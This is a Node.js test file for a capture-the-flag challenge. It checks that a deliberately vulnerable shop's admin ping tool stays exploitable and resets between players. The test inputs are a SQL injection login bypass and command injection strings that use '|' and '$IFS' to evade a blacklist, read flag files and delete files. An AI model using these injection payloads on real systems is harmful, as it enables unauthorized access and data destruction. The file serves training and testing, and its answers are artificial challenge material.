// Challenge 3 in the deployed stack: the command runs in the admin-tools container, not in the shop.
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { startShop } = require('../helpers/server');
const { Client } = require('../helpers/client');
const flag = require('../../config/flags');

const posix = { skip: process.platform === 'win32' ? 'needs a POSIX shell' : false };
let shop;
let tools;
let dir;
before(async () => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'tools-test-'));
  tools = require('../../tools/server').start({ port: 0, dir });
  await new Promise((r) => tools.once('listening', r));
  process.env.TOOLS_URL = `http://127.0.0.1:${tools.address().port}`;
  shop = await startShop();
});
after(async () => {
  tools.close();
  tools.closeAllConnections();
  await shop.close();
});

async function ping(host) {
  const c = new Client(shop.url);
  await c.login("admin' --", 'x');
  return (await c.post('/admin/tools/ping', { host })).text;
}

test('3: the injected command runs next to the flag of challenge 3', posix, async () => {
  assert.ok((await ping(`127.0.0.1|head$IFS${dir}/fl*`)).includes(flag(3)));
});

test('3: a player cannot spoil the challenge for the next one', posix, async () => {
  await ping(`1|rm$IFS${dir}/fl*`);
  await ping(`1|touch$IFS${dir}/junk`);
  assert.ok((await ping(`127.0.0.1|head$IFS${dir}/fl*`)).includes(flag(3)));
  assert.doesNotMatch(await ping(`1|ls$IFS${dir}`), /junk/);
});

test('3: the blacklist still applies', async () => {
  assert.match(await ping('127.0.0.1;id'), /Forbidden input detected/);
});

test('3: the shop keeps no copy of the flag file when the tool has its own container', () => {
  assert.equal(fs.existsSync(process.env.SERVER_FLAG_FILE), false);
});

test('3: the page says so when the tool is down', async () => {
  const url = shop.config.toolsUrl;
  shop.config.toolsUrl = 'http://127.0.0.1:1';
  try {
    assert.match(await ping('127.0.0.1'), /Try again in a minute/);
  } finally {
    shop.config.toolsUrl = url;
  }
});
